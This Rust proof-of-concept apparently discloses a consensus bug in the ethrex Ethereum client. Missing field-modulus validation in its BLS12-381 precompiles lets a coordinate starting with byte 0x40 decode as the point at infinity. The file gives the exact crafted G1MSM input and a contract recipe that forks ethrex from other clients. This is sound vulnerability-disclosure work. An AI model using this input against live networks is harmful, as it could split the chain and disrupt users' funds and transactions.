//! Demonstrates a forking transaction between ethrex and the other four
//! Prague EVM clients (go-ethereum, reth, besu, nethermind).
//!
//! ## Bug
//!
//! ethrex's `parse_coordinate` (precompiles.rs:1943) does not validate that a
//! BLS12-381 field element is < p before passing it to the `bls12_381` crate's
//! `G1Affine::from_uncompressed`.  That function interprets the top three bits
//! of byte 0 as BLS serialization flags.  Bit 6 (0x40) means "point at
//! infinity", so a coordinate whose first byte is 0x40 is silently decoded as
//! the identity point instead of being rejected.
//!
//! All other clients validate the raw field element against the modulus first,
//! so they reject the input as invalid.
//!
//! ## Affected precompiles
//!
//! Every precompile that routes through `parse_coordinate` → `from_uncompressed`:
//! G1MSM (0x0c), G2MSM (0x0e), PAIRING (0x0f).
//!
//! G1ADD/G2ADD are NOT affected — they use lambdaworks with an explicit
//! `>= MODULUS` guard.
//!
//! ## What this binary does
//!
//! 1. Constructs a 160-byte G1MSM input: one (point, scalar) pair where the
//!    x-coordinate starts with 0x40 and the scalar is 1.
//! 2. Runs the input through the ethrex code path (bls12_381 crate).
//! 3. Runs the input through the reth code path (blst).
//! 4. Prints both results and confirms the divergence.

use blst::*;

// ───────────────────────────── constants ──────────────────────────────────

/// BLS12-381 field modulus p (big-endian, 48 bytes).
const BLS12_381_P: [u8; 48] = [
    0x1a, 0x01, 0x11, 0xea, 0x39, 0x7f, 0xe6, 0x9a, 0x4b, 0x1b, 0xa7, 0xb6,
    0x43, 0x4b, 0xac, 0xd7, 0x64, 0x77, 0x4b, 0x84, 0xf3, 0x85, 0x12, 0xbf,
    0x67, 0x30, 0xd2, 0xa0, 0xf6, 0xb0, 0xf6, 0x24, 0x1e, 0xab, 0xff, 0xfe,
    0xb1, 0x53, 0xff, 0xff, 0xb9, 0xfe, 0xff, 0xff, 0xff, 0xff, 0xaa, 0xab,
];

// ───────────────────────────── helpers ────────────────────────────────────

/// Build the 160-byte EVM input for a single-pair G1MSM call.
///
/// Layout (EIP-2537):
///   bytes[  0.. 16]  zero padding for x
///   bytes[ 16.. 64]  x coordinate (48 bytes, big-endian)
///   bytes[ 64.. 80]  zero padding for y
///   bytes[ 80..128]  y coordinate (48 bytes, big-endian)
///   bytes[128..160]  scalar       (32 bytes, big-endian)
fn build_g1msm_input(x_coord: &[u8; 48], y_coord: &[u8; 48], scalar: &[u8; 32]) -> [u8; 160] {
    let mut buf = [0u8; 160];
    buf[16..64].copy_from_slice(x_coord);
    buf[80..128].copy_from_slice(y_coord);
    buf[128..160].copy_from_slice(scalar);
    buf
}

// ──────────────────── ethrex path (bls12_381 crate) ──────────────────────

/// Mirrors the code path in ethrex's `bls12_g1msm` → `parse_g1_point` →
/// `parse_coordinate` → `G1Affine::from_uncompressed`.
///
/// Returns `Ok(128-byte output)` on success, `Err(reason)` on failure.
fn ethrex_g1msm(input: &[u8; 160]) -> Result<[u8; 128], &'static str> {
    use bls12_381::{G1Affine, G1Projective, Scalar};

    // ── parse_coordinate (precompiles.rs:1943) ──
    // Checks: first 16 bytes must be zero.
    // BUG: does NOT check coord < p.
    if input[0..16] != [0u8; 16] {
        return Err("non-zero padding in x");
    }
    let x: [u8; 48] = input[16..64].try_into().unwrap();

    if input[64..80] != [0u8; 16] {
        return Err("non-zero padding in y");
    }
    let y: [u8; 48] = input[80..128].try_into().unwrap();

    // ── parse_g1_point (precompiles.rs:1965) ──
    let point = if x == [0u8; 48] && y == [0u8; 48] {
        // Convention: (0,0) → point at infinity.
        G1Projective::identity()
    } else {
        // Concatenate into the 96-byte layout that from_uncompressed expects.
        let mut g1_bytes = [0u8; 96];
        g1_bytes[..48].copy_from_slice(&x);
        g1_bytes[48..].copy_from_slice(&y);

        // from_uncompressed masks byte[0] &= 0x1F  →  0x40 triggers infinity.
        let affine: Option<G1Affine> = G1Affine::from_uncompressed(&g1_bytes).into();
        match affine {
            Some(a) => G1Projective::from(a),
            None => return Err("bls12_381: from_uncompressed rejected the point"),
        }
    };

    // ── parse_scalar (precompiles.rs:2082) ──
    let scalar_be = &input[128..160];
    let mut le = [0u8; 32];
    for (i, &b) in scalar_be.iter().rev().enumerate() {
        le[i] = b;
    }
    let limbs: [u64; 4] = [
        u64::from_le_bytes(le[0..8].try_into().unwrap()),
        u64::from_le_bytes(le[8..16].try_into().unwrap()),
        u64::from_le_bytes(le[16..24].try_into().unwrap()),
        u64::from_le_bytes(le[24..32].try_into().unwrap()),
    ];
    let scalar = Scalar::from_raw(limbs); // Montgomery-reduces mod r

    // ── MSM (precompiles.rs:1590) ──
    let scalar_is_zero = scalar_be.iter().all(|&b| b == 0);
    let result = if scalar_is_zero {
        G1Projective::identity()
    } else {
        point * scalar
    };

    // ── encode output ──
    let mut output = [0u8; 128];
    if !bool::from(result.is_identity()) {
        let unc = G1Affine::from(result).to_uncompressed();
        output[16..64].copy_from_slice(&unc[..48]);
        output[80..128].copy_from_slice(&unc[48..]);
    }
    Ok(output)
}

// ──────────────────── reth / blst path ───────────────────────────────────

/// Mirrors the code path in reth's `p1_msm_bytes` → `read_g1` →
/// `_extract_g1_input` → `read_fp` → `is_valid_be` + `blst_fp_from_bendian`.
///
/// Returns `Ok(128-byte output)` on success, `Err(reason)` on failure.
fn reth_g1msm(input: &[u8; 160]) -> Result<[u8; 128], &'static str> {
    // ── extract_fp (blst.rs:571) ──
    // Strips the 16-byte zero padding from EVM encoding.
    if input[0..16] != [0u8; 16] {
        return Err("non-zero padding in x");
    }
    let x48: &[u8; 48] = input[16..64].try_into().unwrap();

    if input[64..80] != [0u8; 16] {
        return Err("non-zero padding in y");
    }
    let y48: &[u8; 48] = input[80..128].try_into().unwrap();

    // ── is_valid_be (blst.rs:614) ──
    // Rejects field elements >= p.
    if *x48 >= BLS12_381_P {
        return Err("x coordinate >= p (NonCanonicalFp)");
    }
    if *y48 >= BLS12_381_P {
        return Err("y coordinate >= p (NonCanonicalFp)");
    }

    // ── decode point ──
    let mut affine = blst_p1_affine::default();
    unsafe {
        blst_fp_from_bendian(&mut affine.x, x48.as_ptr());
        blst_fp_from_bendian(&mut affine.y, y48.as_ptr());
    }

    // ── on-curve check (blst.rs:387) ──
    if unsafe { !blst_p1_affine_on_curve(&affine) } {
        return Err("point not on curve (Bls12381G1NotOnCurve)");
    }

    // ── subgroup check (blst.rs:439) ──
    if unsafe { !blst_p1_affine_in_g1(&affine) } {
        return Err("point not in G1 subgroup (Bls12381G1NotInSubgroup)");
    }

    // ── scalar ──
    let scalar_be = &input[128..160];
    if scalar_be.iter().all(|&b| b == 0) {
        return Ok([0u8; 128]); // zero scalar → skip
    }

    // Convert to blst_scalar (big-endian → internal little-endian repr)
    let mut scalar = blst_scalar::default();
    unsafe { blst_scalar_from_bendian(&mut scalar, scalar_be.as_ptr()) };

    // ── multiply ──
    let mut p = blst_p1::default();
    unsafe { blst_p1_from_affine(&mut p, &affine) };

    let mut result = blst_p1::default();
    unsafe { blst_p1_mult(&mut result, &p, scalar.b.as_ptr(), 256) };

    // ── encode ──
    let mut result_aff = blst_p1_affine::default();
    unsafe { blst_p1_to_affine(&mut result_aff, &result) };

    let mut output = [0u8; 128];
    if unsafe { !blst_p1_affine_is_inf(&result_aff) } {
        let mut xb = [0u8; 48];
        let mut yb = [0u8; 48];
        unsafe {
            blst_bendian_from_fp(xb.as_mut_ptr(), &result_aff.x);
            blst_bendian_from_fp(yb.as_mut_ptr(), &result_aff.y);
        }
        output[16..64].copy_from_slice(&xb);
        output[80..128].copy_from_slice(&yb);
    }
    Ok(output)
}

// ─────────────────────────────── main ────────────────────────────────────

fn main() {
    println!("ethrex fork demo — BLS12-381 G1MSM infinity-flag bug\n");

    // ── Craft the malicious input ──
    //
    // x = 0x4000…00  (48 bytes, first byte 0x40 — sets the BLS infinity flag)
    // y = 0x0000…00  (48 bytes, all zeros)
    // scalar = 1
    //
    // 0x4000…00 is a huge number, far above the field modulus p = 0x1a01…ab.
    // All correct implementations reject it.  The bls12_381 crate does not,
    // because `from_uncompressed` masks the top bits and reads the infinity
    // flag instead.
    let mut x = [0u8; 48];
    x[0] = 0x40;

    let y = [0u8; 48];

    let mut scalar = [0u8; 32];
    scalar[31] = 1;

    let input = build_g1msm_input(&x, &y, &scalar);

    println!("Precompile : G1MSM (0x0c)");
    println!("Input      : {} ({} bytes)", hex::encode(input), input.len());
    println!("x coord    : {} (>= p, invalid)", hex::encode(x));
    println!("y coord    : {} (zero)", hex::encode(y));
    println!("scalar     : {} (= 1)", hex::encode(scalar));
    println!();

    // ── Run both paths ──

    let ethrex = ethrex_g1msm(&input);
    let reth = reth_g1msm(&input);

    println!("─── ethrex (bls12_381 crate) ───");
    match &ethrex {
        Ok(out) => {
            let is_identity = out.iter().all(|&b| b == 0);
            println!("  result : SUCCESS");
            println!("  output : {}", hex::encode(out));
            println!("  meaning: {}", if is_identity { "identity (point at infinity)" } else { "non-trivial point" });
        }
        Err(e) => println!("  result : FAIL ({})", e),
    }

    println!();
    println!("─── reth / go-ethereum / besu / nethermind (blst) ───");
    match &reth {
        Ok(out) => {
            println!("  result : SUCCESS");
            println!("  output : {}", hex::encode(out));
        }
        Err(e) => println!("  result : FAIL ({})", e),
    }

    println!();
    match (&ethrex, &reth) {
        (Ok(_), Err(_)) => {
            println!(">>> FORK: ethrex returns success, all others return error <<<");
            println!();
            println!("A contract that STATICCALLs 0x0c with this input and");
            println!("SSTOREs the return flag will have slot 0 = 1 on ethrex,");
            println!("slot 0 = 0 on every other client.");
        }
        (Err(_), Ok(_)) => println!(">>> FORK (reversed): ethrex fails, others succeed <<<"),
        (Ok(a), Ok(b)) if a != b => println!(">>> FORK: both succeed, different output <<<"),
        _ => println!("No fork (same behaviour)."),
    }

    println!();
    println!("─── Sanity: same input with a valid point ───");
    println!();

    // Use the G1 generator: known good point that every client accepts.
    let gen_x = hex::decode(
        "17f1d3a73197d7942695638c4fa9ac0fc3688c4f9774b905a14e3a3f171bac586c55e83ff97a1aeffb3af00adb22c6bb"
    ).unwrap();
    let gen_y = hex::decode(
        "08b3f481e3aaa0f1a09e30ed741d8ae4fcf5e095d5d00af600db18cb2c04b3edd03cc744a2888ae40caa232946c5e7e1"
    ).unwrap();

    let mut gx = [0u8; 48];
    let mut gy = [0u8; 48];
    gx.copy_from_slice(&gen_x);
    gy.copy_from_slice(&gen_y);

    let good_input = build_g1msm_input(&gx, &gy, &scalar);

    let e = ethrex_g1msm(&good_input);
    let r = reth_g1msm(&good_input);

    match (&e, &r) {
        (Ok(a), Ok(b)) if a == b => println!("  Both return SUCCESS with identical output.  (no fork)"),
        (Ok(a), Ok(b)) => {
            println!("  Both succeed but outputs differ!");
            println!("    ethrex: {}", hex::encode(a));
            println!("    reth:   {}", hex::encode(b));
        }
        _ => println!("  Unexpected: one side failed on a valid generator point."),
    }
}
